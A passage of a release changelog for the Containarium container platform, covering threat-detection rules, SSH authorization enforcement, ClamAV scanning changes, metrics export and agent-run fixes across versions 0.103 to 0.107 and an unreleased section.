- **An armed backend whose threat sentry is not running raises a finding** (#2634). With `CONTAINARIUM_THREAT_SENTRY=1` set, a new sentry-health loop checks `GetSentryStatus` at daemon start and every 60 s; while the state is `UNAVAILABLE` or `DEGRADED`, or a rule is unhealthy, it upserts a MEDIUM `SENTRY_UNAVAILABLE` finding (new `ThreatRuleId` 8, no tenant or container) whose subject is the reason `containarium security sentry status` prints (an unhealthy rule's error text is dropped from the subject so a varying panic message still dedupes, and kept in the evidence note), delivered to the findings webhook like any other finding. A changed reason opens a new finding and resolves the old one; recovery resolves it, including a row left open by an earlier daemon process. The finding store and webhook notifier are now built whenever the sentry is armed and the audit store is up, not only when the eBPF object loaded. An unhealthy rule now also appears in the status `reason` (`rule <RULE> unhealthy: <error>`). A backend without the variable set runs no loop and raises nothing. Not covered: with no audit store (no Postgres) no finding can be recorded; the daemon logs a warning and the status still reports `UNAVAILABLE`.
- **Threat detection flags cryptomining behaviour** (#2635). A new HIGH rule, `THREAT_RULE_ID_MINING_BEHAVIOR`, fires when a container's mean CPU over a 5-minute window reaches `min(1.5 cores, 0.75 × its limits.cpu)` while it holds a flow of at least 3 minutes to a stratum port (3333, 4444, 5555, 7777, 14444, 14433) or a listed bad destination; subject is the destination `ip:port` and the evidence carries a CPU summary (mean, peak, window, samples) plus the flow's 5-tuple, bytes, first/last seen and what matched it (`port:<n>` or `bad-destination:<cidr>`; new `FlowEvidence` fields `first_seen`, `last_seen`, `matched`). CPU comes from the metrics collector's existing per-container read (no new Incus polling). Thresholds are persisted under the daemon config key `threatdetect.mining_behavior.thresholds`; window is capped at 128 min; the CLI to set them follows in #2636.
- **The mining-behavior rule works without a metrics collector** (#2645). When the threat sentry is armed and no metrics collector runs (no VictoriaMetrics URL, e.g. BYOC hosts), the CPU sampler polls Incus itself every 30 s — one `GetContainerMetrics` call per running container, stopped containers never queried — and feeds the same CPU-sample path; where the collector runs, it stays a hook on the collector and no second poller starts. `containarium security sentry status` prints the source as `cpu-sampler: metrics-collector`, `cpu-sampler: standalone (30s)` or `cpu-sampler: unavailable (<reason>)` (new `GetSentryStatusResponse.cpu_sampler` field, also in the MCP `security_sentry_status` output).
- **The sentinel can enforce live SSH authorization: `ssh-authz-plugin --ssh-authz-enforce`** (#2520). Off by default; audit-only behavior is unchanged. When on, a key the backend's daemon denies is refused at the sentinel, and yaml's static `authorized_keys` is never consulted for it. Every deny reason counts, including `UPSTREAM_UNAVAILABLE` once the outage grace (`--ssh-authz-grace`, 5m) has passed, so a backend outage longer than the grace window refuses new raw-key logins. Each refusal appends a `denied` record with `enforced=true` to the session JSONL (`--records-file`), which is shipped as an `ssh_session_denied` audit row; open and close rows of enforced sessions carry `enforced=true`. The plugin reopens the file on SIGHUP, and the module's logrotate stanza also signals an `ssh-authz-plugin` running with `--ssh-authz-enforce` (never an audit-only one, so an older binary is not stopped by rotation). The Terraform module gains `ssh_authz_enforce` (default `false`). Known gap: sshpiperd v1.6.1 moves its plugin chain only forward, so a client that first offers a deferred credential, such as any certificate, can then log in with a denied key that is still in the static file. See `docs/SENTINEL-SSH-AUTHZ.md`.
- **Process policy: what a HIGH mining finding does to its box — `ALERT` (default), `THROTTLE` or `FREEZE` — with one-command release and a TTL backstop** (#2636). `ProcessPolicy` is stored per backend with an optional per-container override (effective policy = override → backend default → built-in `ALERT`/`10%`/24h), through `GetProcessPolicy`/`SetProcessPolicy` (`/v1/security/process-policy`). A responder behind the finding store acts once per container: `THROTTLE` records the box's `limits.cpu`/`limits.cpu.allowance` in the new `security_actions` table and sets the allowance; `FREEZE` pauses the instance through Incus with memory and disk kept. `ReleaseProcessAction` (`POST /v1/security/process-policy/release`) restores exactly what was recorded and resolves the finding; an action nobody releases is undone after its TTL and a MEDIUM `PROCESS_ACTION_EXPIRED` finding says so. Every apply, release, expiry and failure is an audit entry (`security.action`) and the finding carries a `response` field. `process-policy set` with `mining_behavior` writes the mining-behavior thresholds (#2635) to the same config key the rule reads. On a backend without Postgres the responder applies `ALERT` only, whatever the policy says. The Incus client gains `FreezeContainer`/`UnfreezeContainer` and the raw `SetCPUConfig`. CLI: `containarium security process-policy get|set|release`; `security sentry status` reports `DEGRADED (no persistence): responses disabled` when findings are not persisted.
- **`TERMINATE_USER_SESSIONS` orders are scoped to an org's boxes on shared hosts** (#2546). The order now honours the assignment's `org_id`: when set, sessions end only on boxes owned by that org (and a skipped box's host jump account is left alone); unset keeps the whole-host behaviour, and the operator-facing `TerminateUserSessions` RPC is unchanged. A box whose tenant cannot be matched to the org is skipped, not guessed, so an order must carry the same org id the platform stamps on that org's boxes; a mismatch ends nothing. No proto change.
- **Bridge DNS drift raises gauges and built-in alerts** (#2194). After every finished pass the bridge DNS reconciler records `bridge_dns_in_sync`, `bridge_dns_drift_passes`, `bridge_dns_last_pass_timestamp` and `bridge_dns_last_applied_timestamp`, and the built-in vmalert rules gain a `bridge_dns_alerts` group: `BridgeDNSOutOfSync` (critical, 10 m), `BridgeDNSReconcilerStale` (warning, no finished pass for 5 m) and `BridgeDNSDriftRepeating` (warning, more than 3 drift passes in an hour). `bridge_dns_in_sync` is not recorded while the bridge has no record and the operator has not opted in to creating one, since that state is a choice and not a fault; the pass timestamp still is, so a stopped loop is still caught. A host without the reconciler emits no series. Not exercised against a live vmalert.
- **The Gemini engine's run journal says how the model's turn ended** (#2513; the issue's items 2 and 3 are still open). When the model returns no final message, or finishes for a reason other than `STOP`, the journal gains a `status` row with the finish reason, the API's own finish message (capped at 200 characters) and any prompt-block reason; a normal `STOP` with a final message adds no row, and no model output is copied into it. Gemini engine only; the Claude and Codex engines are unchanged.

### Changed

- **Only the box owner can start a ClamAV scan; the admin role no longer bypasses** (#2655, part of #2631). `TriggerClamavScan` now requires the caller's subject to be the box's owner (new `auth.RequireContainerOwner`), so an operator's admin token gets `PermissionDenied` and system containers are always refused. A service credential that has already authorized the owner (the managed control plane's driver token) passes with the new literal scope `security:trigger-for-owner`; neither the wildcard scope nor an unscoped token carries it. Reads of reports are unchanged. `InstallClamav` is not switched in this change.
- **Auto-quarantine no longer releases on a `clean` ClamAV verdict** (#2654, part of #2631). The scan is moving inside the tenant's own box (#2631), so its verdict is self-reported and a compromised box could otherwise lift its own quarantine. An `infected` verdict still blocks the tenant's egress (24h TTL, refreshed by each infected scan); release is now by an operator removing the `auto-quarantine: clamav malware` deny rule, or by the TTL. The ClamAV summary counts are documented as self-reported.

### Fixed

- **`InstallClamav` is forwarded to the backend that owns the box** (#2683, part of #2631). `containarium security clamav install <box>` and the `install_clamav` MCP tool ran only against the daemon you asked, so a box on a peer backend failed with a local lookup error. The install now goes to the owning peer exactly as `TriggerClamavScan` does: the caller's token is passed through, an owning peer that cannot be reached is reported as unreachable instead of falling through to the local lookup (which would call the box missing), and a peer older than the install route answers `Unimplemented` ("backend too old"). The forwarded call is not bound by the peer client's 30 s timeout (an install takes minutes; a 20-minute context bounds it), and its body is marshalled as JSON rather than formatted by hand. A test also pins that a per-box scan for a peer's box is queued on the owning peer, not locally.
- **`containarium create --idle-stop` help states the real default** (#2673). It said "Empty = no auto-sleep", which is wrong on the hosted platform, where an org billed per seat defaults to a 30-minute idle-stop. The help and `docs/integrations/pi.md` now give both defaults. The matching opt-out needs a contract decision and is not part of this change.

- **`process-policy get` shows the mining-behavior thresholds the rule is using** (#2675). It printed the stored message, whose fields are zero for anything never set (`min cores 0`, empty ports), instead of the effective values; it now prints the effective thresholds.

- **Correction: v0.107.0 did not restore malware scans** (#2656, part of #2631). The v0.107.0 note that malware scans can read root-only files again was wrong. Running `clamd` as root inside the scanner container does not help, because the tenant rootfs is owned by host root and that user is unmapped in the scanner container's user namespace, so every scan was still recorded `incomplete`. Malware scanning is being rebuilt to run inside the tenant's own box, started by its owner (#2631). The ISO 27001 A.8.7 row is downgraded to Partial, the README no longer lists ClamAV as a platform-wide scan, and `docs/security/SECURITY-FAQ.md` states what the platform does and does not read.
- **Persistent findings reach the webhook once per interval, not on every upsert** (#2643). A condition that stayed true re-posted every evaluation cycle (a bad-destination flow every 15 s, `SENTRY_UNAVAILABLE` once a minute) because only the stored row deduped, not the delivery. A finding is now delivered when it is new, when its severity escalates, when the re-notify interval has passed (default 1 h, `CONTAINARIUM_THREAT_WEBHOOK_RENOTIFY_MINUTES`), and once when it resolves. **Behaviour change:** resolutions were never delivered before, so a configured webhook now also receives one with `state: FINDING_STATE_RESOLVED`. The gate is in memory: after a daemon restart an open finding is delivered once more on its next write.
- **The Cloud Monitoring host dashboard reads the series that v0.100.0+ hosts actually write** (#2608; not closed, the live import is still to be checked). All 15 widgets now select `resource.type = "prometheus_target"` with `prometheus.googleapis.com/containarium.<name>/gauge` or `/counter`, instead of `workload.googleapis.com/…` on `gce_instance`; hosts older than v0.100.0 need their own copy of the dashboard. A CI test now rejects the old series type named as current anywhere under `deploy/` or `docs/`. Not verified against live ingestion: someone with a project and a v0.106.0 host should import the JSON and check every tile.

### Removed

- **The platform no longer starts malware scans, and no longer mounts tenant rootfs into the security container** (#2657, part of #2631). Removed: the scan 5 minutes after daemon start, the 24-hour scan loop, the scan 2 minutes after a box is created, and scan-all (`TriggerClamavScan` with a blank `container_name` is now `InvalidArgument` for an admin; the web UI's "Scan All" button is gone). The disk-device mount of a tenant's rootfs and ClamAV provisioning in the security container (including v0.107.0's clamd-as-root change, which did not help) are removed; the security container stays for the ZAP scanner. A scan requested for one box now records an `incomplete` report (never `clean`) until the in-box scan runner lands. `--disable-security-scanner` now only skips the scan job queue and report store.

### Internal

- **The box-run start tests no longer race their own temp dir, and skip on non-Linux** (#2677). A run started by a test kept writing its log and exit sidecar after the test returned, so `t.TempDir`'s cleanup intermittently failed with `directory not empty` in CI (`TestStartBoxRun_RotatesAFinishedRunUnderTheSameName`). The shared `boxRunStartServer` helper now drains every run the test started before the directory is removed. The same tests failed on macOS because the spawn and stop scripts use `setsid` and `ps -eo`, which only exist in the Linux boxes they model; they now skip there with that reason.

## [0.107.0] - 2026-10-18

_Malware scans can read root-only files in scanned rootfs (they were all recorded incomplete), threat detection stops counting observation-only denies, a new alertable signal for backup-health read failures, and managed session termination reports ids it cannot map._

### Fixed

- **Malware scans can read root-only files again** (#2631). The scanner container's `clamd` ran as the unprivileged `clamav` user, so scanning a tenant rootfs hit `Access denied` on `/etc/shadow`, `/etc/sudoers` and every other root-only file, `clamdscan` exited 2, and every scan was recorded `incomplete` (before #2496, falsely `clean`). `clamd` now runs as root inside the unprivileged, read-only-mount scanner container; new hosts are provisioned that way and existing hosts are converged on daemon start (clamd restarts once, reloading its signature database). Not covered: tenants created `security.privileged=true` keep host-uid-0 files the unprivileged scanner container cannot map, so their scans stay `incomplete` until that is addressed separately.
- **The metrics-export docs and a code comment named the wrong Cloud Monitoring series after the OTLP migration (v0.100.0)** (#2609). Since the OTLP exporter the series are written in Google's Prometheus namespace on a `prometheus_target` resource (`prometheus.googleapis.com/<name>/gauge` for gauges, `.../counter` for monotonic counters), not as `workload.googleapis.com/<name>` on `gce_instance`. `docs/METRICS-EXPORT-DEADMAN-ALERT-RUNBOOK.md` and the quickstart gave alert and Metrics Explorer filters for the old type, so a policy built from them is created without error and never selects any data; the filters in the heartbeat, provisioning-failure and backup-health examples now match a live v0.106.0 host. The sentinel and `platform.tunnel.state` examples follow from the instrument kinds in the code but have not been observed on a live host and are marked as such. The runbook also told operators to run `gcloud monitoring metrics-descriptors list`, which no current SDK has; it now uses the REST `metricDescriptors` call, and a new section explains the mapping and how to check that a filter selects data. The stale dashboard `deploy/monitoring/gcm-containarium-hosts.json` is tracked separately in #2608.
- **Threat detection's deny-burst rule no longer fires on observation-only traffic** (#2612). The BPF program emits a deny event for a `log_only` would-deny exactly as for a real drop, and the rule counted both, so the documented "sentry without enforcement" setup raised MEDIUM fence-probing findings for traffic nothing blocked. The rule now counts enforced drops only; set `CONTAINARIUM_THREAT_DENY_BURST_COUNT_LOG_ONLY=true` to count would-denies as well. See `docs/THREAT-DETECTION-SENTRY-GUIDE.md` for a soak-first procedure.
- **A managed `TERMINATE_USER_SESSIONS` order resolves the control plane's user id to a local login** (#2602). The decider now remembers `(credential, control-plane user id, local login)` for each managed SSH ALLOW (in memory; DENY decisions are never recorded), and the terminate handler walks those logins. An id that maps to nothing is reported as unmapped (`ssh_sessions.terminate_assignments{outcome="unmapped"}`, kept apart from `ended`) instead of counting as success. After a daemon restart a user is mappable again on their next login.
- **`network-guard status` no longer reports a hand-made VM as managed because of the sshd posture marker** (#2619). `user.containarium.sshd_policy` is stamped on every box the posture reconciler brings under policy, including ones Containarium does not own, and any `user.containarium.*` key used to count as ownership. Posture markers are now excluded (a deny-list, so an unknown future `user.containarium.*` key still counts as ownership and never hides an unguarded tenant), and the status output states why each entry is unresolved.
- **The startup base-script reconcile no longer runs a package-index update, and skips core containers** (#2617). On every daemon start the `ntp` base script (only `timedatectl set-timezone`) ran `apt-get update` first on every running container, generating mirror traffic and a warning per container where it failed. A base script with no packages now skips the update, core-role containers are excluded, and the per-container warnings collapse into one summary line. The root cause of the `Command not found` seen on some containers is not established.

### Added

- **`containarium.backup.health_read_failures`, an alertable signal when the backup-health read fails** (#2305). A persistent read fault (permissions, disk, corruption) used to drop every tenant from `containarium.backup.last_success_age_seconds` with only a log line, and a threshold alert on a series with no points never fires. The new cumulative counter (labels `backend_id`, `hostname`, `region`; no tenant label) is emitted on every tick including zero, so alert on `increase > 0`. It resets on daemon restart. See the backup runbook.

### Removed

- **The unused `pkg/core/coresys` package** (#2624). It had no importers and its constructor fell back to a hardcoded default PostgreSQL password; it never ran, but it read as a hardcoded credential in a public repo.

## [0.106.0] - 2026-10-16

_GCP metrics export works again, scheduled backups stop depending on a token that silently expires, live SSH authorization gets an audit stage and a kill switch, and CLI errors stop printing credentials._

### Fixed

- **GCP metrics export uploads were rejected on every tick since v0.100.0** (#2590). Google's OTLP ingestion reads the target project from the `gcp.project_id` resource attribute; the OTel GCP detector reports it as `cloud.account.id`, so every upload failed with `Resource is missing required attribute "gcp.project_id"` and no host, platform or backup-health series reached Cloud Monitoring. The exporter now maps `cloud.account.id` to `gcp.project_id`, falling back to the Application Default Credentials project, and keeps an existing `gcp.project_id` untouched. Hosts with export already enabled recover on the first daemon restart after upgrading; check `containarium monitoring export status` for an empty `last error`. The backup-health series (`containarium.backup.last_success_age_seconds`, #2294) belongs to the `platform` group, which is not enabled by default: `containarium monitoring export enable --provider gcp --groups host,platform`.
- **CLI errors no longer print credentials** (#2595). A secret-valued flag whose default came from an environment variable (`--token` from `CONTAINARIUM_TOKEN`, `--tunnel-token`, `--sentinel-auth-secret`, and the four `sentinel` `--secret` flags) had its value rendered as the flag's default, so any command that made cobra print usage (bad arguments, a failed API call, `--help`) wrote the full secret to the terminal or CI log. The displayed default is now blank; the flag still takes its value from the environment, with unchanged precedence. A test walks the whole command tree and fails any secret-named flag that advertises a default.
- **A failed `clamdscan` run is recorded as `incomplete`, never `clean`** (#2496). `clamdscan` exits 2 on a scan error with no `FOUND` lines, so a status derived from stdout alone read as clean and fed the auto-quarantine release path. Findings still classify as `infected` even when the scan also errors; an error without findings is `incomplete`, with the exec error and stderr kept in the report, and the auto-quarantine hook ignores it. The security summary RPC does not count `incomplete` yet. The clamd configuration investigation in the issue is operational and still open.
- **`network-guard status` no longer reports DEGRADED because of an instance Containarium does not manage** (#2396). The tenant guard put every instance it could not attribute to a tenant in `unresolved`, which degrades the verdict, so a host with any hand-made instance or VM read DEGRADED permanently and `network-guard status` exited non-zero. An instance that carries no `user.containarium.*` config key is now listed under a new `unmanaged` list (`GuardStatus.unmanaged`, proto field 10, additive; printed as `unmanaged:` lines and carried in `--json`). It is shown, left unguarded, and never degrades the verdict. An instance that does carry Containarium keys but still resolves to no tenant stays `unresolved` and still degrades. The host-level `containarium doctor` posture check reads Incus directly and is unchanged.
- **A dispatched agent run is told where its checkout is, and an empty run says why it failed** (#2512, #2513). The runtime does not read `workspace.json`, so file tools rooted at the home directory. The workspace seed now appends the checkout path and commit to the run's system prompt when the fetch succeeded. An empty final message is logged with the run id, and the dispatch failure reason names the broken contract. Binding the checkout in the runtime itself, and journalling the model's final message, remain open on the issues.

### Changed

- **`containarium token generate` fails loudly on an out-of-range `--expiry`** (#2592). `--expiry 0`, an empty value, a negative value, or anything above the cap (720h by default, `CONTAINARIUM_MAX_TOKEN_EXPIRY_HOURS`) now exits non-zero with a message naming the cap, where it previously produced a token capped at 30 days without saying so. Human output always prints the actual expiry. The `--help` text no longer promises non-expiring tokens or a one-year service token; there are none. **Upgrade note:** any script that passes `--expiry 0` or a value above the cap now fails; mint with `--expiry 720h` (or less) instead. The server-side clamp is unchanged.
- **Scheduled backups can mint a short-lived token per run** (#2592). Set `CONTAINARIUM_JWT_SECRET_FILE` in `backup.env` and `scripts/backup-all-tenants.sh` mints a 2h `backup-scheduler` token at the start of every run, ignoring any static `CONTAINARIUM_AUTH_TOKEN`; if the mint fails the run exits 1 rather than falling back. There is then nothing to expire or rotate. This is for the host that runs the daemon: it is the host that holds the signing secret, which must never be copied to a remote runner. Remote runners keep the static-token path and, because tokens cap at 30 days, own re-minting it before it lapses; an expired token fails every run with `invalid token`. `docs/DB-BACKUP-OPERATIONS.md` no longer describes the static token as non-expiring. Operators on a static token: after upgrading, set the variable. The static `CONTAINARIUM_AUTH_TOKEN` line is then ignored, so leave it in place until any job of your own that rotates it (an operator-side timer, not shipped here) has been retired; such a job usually expects exactly one `CONTAINARIUM_AUTH_TOKEN` line and fails every run without it. Then delete the line.

### Added

- **`TerminateUserSessions` RPC and `containarium sessions terminate --user <name>`: end every live SSH session a user holds on a backend, deleting nothing** (#2522). `POST /v1/users/{username}/sessions:terminate`, a CLI command and an MCP tool share one function. It ends sessions in the owner's box and in every collaborator box (`loginctl terminate-user`, then `pkill -KILL -u`), and on the host jump account, and leaves accounts, homes, sudoers and `authorized_keys` alone. Requires `ssh:write`. If the collaborator lookup fails the owner box is still handled and the error is returned so the call can be retried.
- **Managed SSH authorization is forwarded to the cloud control plane** (#2525). On an enrolled host the decider runs local hosted-account checks first, then forwards `AuthorizeSSHRequest` unchanged over the host-bearer channel with a 2 s deadline. Transport errors, timeouts and non-OK responses map to `DENY UPSTREAM_UNAVAILABLE`; cloud responses, including `cache_ttl` and approval data, are returned verbatim. The forwarder is only constructed when enrollment is present.
- **The sentinel audits live SSH authorization, audit-only, with bounded outage grace** (#2518). A new `sentinel ssh-authz-plugin`, chained before the session observer, records `user_id`, `authz_decision`, `deny_reason` and `enforced=false` in the session records; every result still defers to the existing routing plugin, so it cannot change who gets in. Positive decisions are cached per backend, login and key fingerprint; a transport error or HTTP 5xx may reuse a positive younger than the default five-minute grace, grace reads never renew it, and an authoritative denial invalidates older positives. Verifying it against a deployed daemon needs the signed authorization endpoint from #2516 / #2517.
- **The documented shape of a tenant-bound backup-verifier token, with a test that pins its reach** (#2401). `docs/DB-BACKUP-OPERATIONS.md` gives the `token generate` invocation for a non-admin token bound to one tenant with exactly `backups:read,backups:write`. `TestBackupScopedToken_AllowsOwnBackupsOnly` shows it can list and verify its own tenant's backups and is denied another tenant's backups, other tenants' containers, `ListContainers` and `GetSecret`. Note: `ListBackups` naming another tenant does not fail; it is rewritten to the caller's own tenant, so it returns the caller's records and leaks nothing. The criterion that the invocation works against a real daemon in the e2e lane is not met yet.

### Internal

- Legacy `buf lint` waivers moved from in-source comments to `buf.yaml` (#2549); generated comments change, the API does not.
- A test pins `block-metadata --persist` and the idempotent install of its boot unit (#2300); no production change.
- Tests pin the tracker completion hook's detached contexts and its `RunStarted` compare-and-swap guard, each verified red by reverting the fix it covers (#2051).

## [0.105.0] - 2026-10-16

_Stop a box's code run through the daemon API, per-caller rate limits on the guardrail deploy gate and policy calls, Postgres-backed policy stores that recover without a restart, and a fix that stops a gated deploy reading another tenant's staged dataset._

### Fixed

- **A guardrail-gated recipe deploy reads its dataset only from the caller's own staging directory** (#2414). The staging path was derived from the request's `name`, so a proxy holding an admin token that forwards a user-chosen `name` could make the gate read another tenant's staged dataset. It now uses the authenticated subject; `name` only names the box. Non-admin behaviour is unchanged, because a non-admin deploy already required `name` to equal the subject. A proxy that wants per-user datasets must stage them under its own subject. The `--guardrail-staging-root`, `recipe deploy --guardrail-staging-ref` and MCP `deploy_recipe` help text now says so.

### Added

- **`StopBoxRun` RPC: stop a box's code run with no SSH client** (#2603). `POST /v1/containers/{username}/code-runs/{run_name}:stop` sends SIGTERM (SIGKILL with `force`) to a running run's process group, the daemon-API counterpart to `containarium code stop`. Same access as `StartBoxRun` (ssh:write, box owner or collaborator). It is idempotent: a run that already exited is not signaled and the call succeeds. It refuses a run whose outcome is unknown (its PID may have been reassigned) and any PID the box user does not own, since the run record is writable by that user. A run it stops reads back as exited with status 143 (SIGTERM) or 137 (SIGKILL).
- **Per-subject rate limits on the gated recipe deploy and the guardrail policy `Set`/`Get`** (#2404). A caller over its limit gets `RESOURCE_EXHAUSTED` (HTTP 429) with a retry hint, before the policy is read or anything is snapshotted; admins are not exempt, and ungated recipes are not limited. Defaults are 6 deploys, 10 `Set`s and 120 `Get`s per caller per minute (`--guardrail-deploy-rate-per-minute`, `--guardrail-policy-set-rate-per-minute`, `--guardrail-policy-get-rate-per-minute`, or the matching `CONTAINARIUM_GUARDRAIL_*_RATE_PER_MINUTE` variables); `0` disables a limit. See "Rate limits" in `docs/architecture/guardrail-inbound-and-server-policy.md`.

### Changed

- **Guardrail and coding-tool egress policy stores fail closed while Postgres is unreachable, and now recover without a restart** (#2483). Since #2394 and #2392 both stores start on a store that refuses every read and write, and switch to the Postgres store only once it is installed. Outside Kubernetes the daemon fills in a default Postgres address, so a host whose Postgres is down when the daemon starts answers `containarium guardrail policy` with an error (HTTP 500) and `containarium code egress-policy` with `UNAVAILABLE` (HTTP 503). Before #2394/#2392 it answered from an empty in-memory store, which reported "no policy" and "unrestricted". The daemon now retries the Postgres store install in the background, after 5 s and then doubling to every 60 s, with one log line per attempt. It swaps the store in atomically on the first attempt that succeeds, and the deploy gate and model gateway follow the swap. The retry never installs an in-memory store. Readiness is reported through the standard `grpc.health.v1` service, one status per policy service, served by the REST gateway at `GET /v1/health?service=<name>` (no token). `containarium doctor` prints it as an advisory "Daemon readiness" section that does not change the exit code (new `--daemon-url`, default `http://localhost:8080`). A cloud-enrolled daemon also reports it as advisory `readiness: <service>` checks in its status report. Recovery: start Postgres; the next retry installs the store. See "Guardrail and egress policy stores unavailable" in `docs/security/OPERATOR-SECURITY-RUNBOOK.md`.

## [0.104.0] - 2026-10-15

_The SSH authorization contract and a self-hosted decider with an `ssh_keys` registry, best-effort macOS 11 client builds, and a fix that lets the OpenVAS module drive a real scanner box._

### Fixed

- **OpenVAS module could not run `gvm-cli`, and reported a false critical on every box** (#2426). `gvm-cli` refuses to run as root and `incus exec` starts as root, so the module now runs it as the `_gvm` service user (HOME set to the openvas state directory, where `gvm-tools.conf` lives). Results from the "Report outdated / end-of-life Scan Engine" NVT are dropped: they score CVSS 10 but describe the scanner's own packaging, not the scanned box. `docs/OPENVAS-SCANNING.md` now lists the scanner box requirements.

### Added

- **SSH live authorization contract** (#2516). `proto/containarium/v1/ssh_authz.proto` defines `SSHAuthzService.Authorize` (`POST /v1/ssh/authorize`) with its request/response messages and the `SSHKeyType`, `SSHAuthzDecision` and `SSHDenyReason` enums from `docs/architecture/ssh-live-authorization.md`. The daemon serves it as a stub that returns `Unimplemented` (HTTP 501) until the decider lands. The REST route accepts only a valid sentinel request signature: unsigned or bad signatures get 401, a JWT is not accepted, and a verified call carries the new `ssh:authorize` scope. `SSHSessionRecord` gains `user_id`, `authz_decision`, `deny_reason` and `enforced` (fields 11-14), and `SSHSessionPhase` gains `SSH_SESSION_PHASE_DENIED`; ingest does not handle them yet. The vendored actuation contract gains `ActuationService.AuthorizeSSH` (same messages) and `Assignment.kind` / `Assignment.user_id` with an `AssignmentKind` enum (`UNSPECIFIED` is read as `CONTAINER`); the daemon does not act on `kind` yet, and the cloud repo's copy of `actuation_service.proto` must be synced.
- **Self-host SSH authorization decider and `ssh_keys` registry** (#2517). On a daemon with Postgres and no cloud enrollment (LXC runtime), `SSHAuthzService.Authorize` now answers from local state instead of `Unimplemented`: the login must be a live jump account (box present, non-empty `authorized_keys`, and a collaborator row for `<owner>-container-<collab>` logins), else `DENY NO_ACCESS`; the offered key's fingerprint must be in the new `ssh_keys` table and not revoked, else `DENY UNKNOWN_KEY`; and with `--ssh-authz-max-key-age` (env `CONTAINARIUM_SSH_AUTHZ_MAX_KEY_AGE`, default `0` = no limit) a key registered at least that long ago is `DENY KEY_EXPIRED`. An ALLOW carries `user_id` (the jump account, or the collaborator's name for a collaborator account) and a 30 s `cache_ttl`. The registry shares the collaborator store's Postgres pool and is keyed by fingerprint: the first registration of a key wins, `RemoveSSHKey` revokes the key for every account, and re-adding a revoked key registers it afresh. Box-creation keys (`box_create`), `AddSSHKey` (`api`) and `AddCollaborator` (`collaborator`) register keys; on start the daemon backfills keys already in `/home/*/.ssh/authorized_keys` (`backfill`, skipping the sentinel's marked key), which is idempotent and never re-activates a revoked key. `AddSSHKey` and `RemoveSSHKey` now fail if the registry write fails, so the caller can retry. New `sshkey.ParseType` classifies ed25519, RSA, ECDSA and the two FIDO2 `sk-` key types. A cloud-enrolled daemon still answers `Unimplemented`; managed-mode forwarding is #2525.
- **Box runs: `run_name`, `structured_output` and a capability list** (cloud#2627, cloud#2633). `StartBoxRunRequest` gains `run_name` (field 5) and `structured_output` (field 6); `SystemInfo` gains `capabilities` (field 30). `run_name` names the run exactly (validated like `session_id`, `INVALID_ARGUMENT` otherwise; names ending in `.stderr` or `.<digits>` are refused because they alias derived files), so a caller can pick a unique name per run: the rotation and "already running" rules apply to that name, and it never collides with the default `code` run of a member's own `containarium code run`. `structured_output` runs Claude Code with `--output-format json`: the run's log is exactly the engine's JSON result object, stderr goes to `<run_name>.stderr.log`, and `ListBoxRuns` decodes the object as JSON once the run has exited and reports its top-level `session_id` as `BoxRun.session_id` (nested keys are ignored; invalid or truncated JSON yields no id); stderr is in `/tmp/agent-box/<run_name>.stderr.log` and is not served by `TailBoxRunLog`; other engines are `FAILED_PRECONDITION`, and `false` (the default) leaves plain-text runs unchanged. `GetSystemInfo` now lists `box_run_name` and `box_run_structured_output` in `capabilities`, so a caller can check before sending fields that an older daemon's REST gateway would reject. See `docs/BOX-RUN-API.md`.

### Fixed

- **A fresh run no longer adopts the previous conversation's session id** (cloud#2633). Session discovery took the newest file in the engine's session directory and polled immediately, before the new run had created its own, so `session_id` usually named the previous conversation and a later `--resume` would continue the wrong one. Discovery now lists the directory just before the engine starts, polls the whole budget (about 12 s, or until the run exits) rather than stopping at the first new entry, and adopts an entry only if exactly one was created afterwards; none, or several (for example a member's interactive session plus this run's, in either order), leaves the id empty; an older entry is never used. Plain-text ids are best effort: a caller that needs the id reliably must use `structured_output`. A `continue_session` run gets no discovered id. This applies to the daemon, `containarium code run` and the MCP `code_run` tool. `code run --session` now records the given id as the session sidecar directly.
- **macOS 11 client builds (best effort).** Each release now also publishes `containarium-darwin-amd64-macos11` and
  `containarium-darwin-arm64-macos11`. Stock Go 1.25+ only targets macOS 12, so these are built by
  `scripts/build-macos11.sh` with a privately patched toolchain (Go 1.24's certificate verification and a macOS 11.0
  minimum version). They are published beside, never instead of, the normal macOS assets. CI can only verify the build,
  not run it on macOS 11.

## [0.103.3] - 2026-10-13

_A third patch for coding-agent boxes: the `containarium` MCP server now works with Claude Code and lists its tools for a box token. Boxes keep the `mcp-server` they were provisioned with, so existing boxes need it re-installed (`code install` with this release)._

### Fixed

- **`mcp-server` works with Claude Code, and lists its tools for a box token** (#2529). Two defects made a coding-agent box's `containarium` MCP server unusable. (1) It answered every line it read, including *notifications* (messages with no `id`): `notifications/initialized`, which every MCP client sends to close its handshake, got `{"id":null,"error":{"code":-32601,"message":"Method not found"}}`. JSON-RPC says a server must not reply to a notification, and Claude Code's client rejects `id: null` and drops the connection about a second after it opens, so the agent saw its tools as failed. Notifications are now consumed silently (and not executed); requests still get replies, an unknown method with an id is still -32601, a parse error keeps its `id: null` reply, and `ping` is answered. (2) `tools/list` filtered the catalog by the token's scopes, and a box principal token carries `git:credential` and `mcp:user`, which no tool requires, so it listed **no tools**. A token with the `mcp:user` scope now skips this advisory client-side filter (the control plane applies the person's role on every call); every other token narrows exactly as before. Existing boxes keep the `mcp-server` they were provisioned with and need it re-installed (`code install` with this release).

## [0.103.2] - 2026-10-13

_A second patch for hosted tracker dispatch: a dispatched run's agent can now call its tracker tools. Runs started on 0.103.1 provisioned their box but ended at the first tool call. A daemon upgrade is enough; existing skill boxes pick it up on their next run._

### Fixed

- **A tracker-dispatched run can call its tracker tools** (#2508). The daemon seeds the platform MCP with a plain-`http://` URL to itself over the box's bridge, and the MCP client has refused any `http://` base URL since the C-HIGH-1 hardening unless `CONTAINARIUM_MCP_ALLOW_INSECURE=true` — which nothing set. Every dispatched run therefore failed at its first tracker tool call with `MCP client refuses http:// baseURL`. The seed's command is now `env CONTAINARIUM_MCP_ALLOW_INSECURE=true mcp-server`, scoping the opt-in to that one process on the box's private bridge. The seed is rewritten on every run, so an existing skill box needs the daemon upgrade only.
- **Platform build constraints for `hostcheck` and `agent-box` are corrected** (#2507): the agent-box sources are excluded from Windows builds, and CI now cross-compiles `hostcheck` for Windows and the client and `agent-box` for macOS and fails if `agent-box` becomes Windows-buildable. No change to Linux behaviour.

## [0.103.1] - 2026-10-13

_A patch release for hosted agent runs: a token that holds only `agents:run` or `crews:run` can now provision a skill's box the first time that skill runs on a daemon. Deployments that dispatch skills from the control plane (tracker dispatch) need this before the dispatch can work._

### Fixed

